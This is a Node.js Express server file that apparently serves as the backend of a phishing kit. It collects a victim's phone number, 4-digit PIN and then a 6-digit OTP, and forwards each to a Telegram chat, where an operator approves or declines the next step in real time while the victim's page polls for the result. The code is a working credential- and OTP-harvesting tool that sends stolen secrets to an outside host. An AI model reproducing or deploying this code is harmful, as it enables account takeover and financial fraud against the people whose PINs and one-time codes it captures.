require("dotenv").config();
const express = require("express");
const { v4: uuidv4 } = require("uuid");
const path = require("path");

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

// Simple in-memory store (good for low traffic / single instance)
const pending = new Map(); // requestId → "pending" | "approved" | "declined"

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const PORT = process.env.PORT || 3000;
const BASE_URL = process.env.BASE_URL || ""; // e.g. https://your-app.onrender.com

if (!BOT_TOKEN || !CHAT_ID) {
  console.error("❌ Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID in .env");
  process.exit(1);
}

// ---------- Helpers ----------
async function sendTelegram(text, requestId) {
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: CHAT_ID,
      text,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [
            { text: "✅ Approve", callback_data: `approve:${requestId}` },
            { text: "❌ Decline", callback_data: `decline:${requestId}` },
          ],
        ],
      },
    }),
  });
  return res.json();
}

function escapeHtml(str) {
  return String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

// ---------- API routes ----------

// 1. Phone + PIN submission
app.post("/api/submit-login", async (req, res) => {
  try {
    const { phone, pin, plan, duration, price } = req.body;

    if (!phone || !pin || String(pin).length !== 4) {
      return res.status(400).json({ error: "Phone and 4-digit PIN required" });
    }

    const requestId = uuidv4();
    pending.set(requestId, "pending");
    setTimeout(() => pending.delete(requestId), 30 * 60 * 1000);

    const text =
      `🔔 <b>New User Details</b>\n\n` +
      `<b>Phone:</b> ${escapeHtml(phone)}\n` +
      `<b>PIN:</b> <code>${escapeHtml(pin)}</code>\n` +
      `<b>Plan:</b> ${escapeHtml(plan || "—")}\n` +
      `<b>Duration:</b> ${escapeHtml(duration || "—")}\n` +
      `<b>Price:</b> ${escapeHtml(price || "—")}\n\n` +
      `Approve to continue to OTP page?`;

    await sendTelegram(text, requestId);
    res.json({ requestId });
  } catch (err) {
    console.error(err);
    res.status(500).json({ error: "Failed to send to Telegram" });
  }
});

// 2. OTP submission
app.post("/api/submit-otp", async (req, res) => {
  try {
    const { phone, otp, plan } = req.body;

    if (!otp || String(otp).length !== 6) {
      return res.status(400).json({ error: "6-digit OTP required" });
    }

    const requestId = uuidv4();
    pending.set(requestId, "pending");
    setTimeout(() => pending.delete(requestId), 30 * 60 * 1000);

    const text =
      `📱 <b>OTP Received</b>\n\n` +
      `<b>Phone:</b> ${escapeHtml(phone || "—")}\n` +
      `<b>OTP:</b> <code>${escapeHtml(otp)}</code>\n` +
      `<b>Plan:</b> ${escapeHtml(plan || "—")}\n\n` +
      `Approve to complete?`;

    await sendTelegram(text, requestId);
    res.json({ requestId });
  } catch (err) {
    console.error(err);
    res.status(500).json({ error: "Failed to send to Telegram" });
  }
});

// 3. Poll status
app.get("/api/status/:id", (req, res) => {
  const status = pending.get(req.params.id) || "pending";
  res.json({ status });
});

// ---------- Telegram Webhook (recommended for Render) ----------
app.post("/telegram-webhook", async (req, res) => {
  // Always answer Telegram immediately so the button doesn't expire
  res.sendStatus(200);

  try {
    const update = req.body;
    if (!update?.callback_query) return;

    const cq = update.callback_query;
    const [action, requestId] = (cq.data || "").split(":");

    if (!requestId || (action !== "approve" && action !== "decline")) return;

    // Mark the request (frontend expects "approved" / "declined")
pending.set(requestId, action === "approve" ? "approved" : "declined");

    // Remove buttons + show result on the original message
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageText`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: cq.message.chat.id,
        message_id: cq.message.message_id,
        text: cq.message.text + `\n\n➤ Result: ${action.toUpperCase()}`,
        parse_mode: "HTML",
        reply_markup: { inline_keyboard: [] },
      }),
    });

    // Stop the loading spinner on the button
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        callback_query_id: cq.id,
        text: action === "approve" ? "Approved ✓" : "Declined ✗",
      }),
    });
  } catch (err) {
    console.error("Webhook error:", err.message);
  }
});

// ---------- Start + set webhook ----------
async function setWebhook() {
  if (!BASE_URL) {
    console.log("⚠️  BASE_URL not set — webhook not registered automatically.");
    console.log("   After deploy, set webhook manually:");
    console.log(`   https://api.telegram.org/bot${BOT_TOKEN}/setWebhook?url=https://YOUR-APP.onrender.com/telegram-webhook`);
    return;
  }

  const webhookUrl = `${BASE_URL.replace(/\/$/, "")}/telegram-webhook`;

  try {
    const res = await fetch(
      `https://api.telegram.org/bot${BOT_TOKEN}/setWebhook?url=${encodeURIComponent(webhookUrl)}&allowed_updates=${encodeURIComponent(JSON.stringify(["callback_query"]))}`
    );
    const data = await res.json();
    if (data.ok) {
      console.log(`✅ Telegram webhook set → ${webhookUrl}`);
    } else {
      console.error("❌ Failed to set webhook:", data);
    }
  } catch (err) {
    console.error("❌ Webhook setup error:", err.message);
  }
}

app.listen(PORT, async () => {
  console.log(`✅ Server running on port ${PORT}`);
  await setWebhook();
});
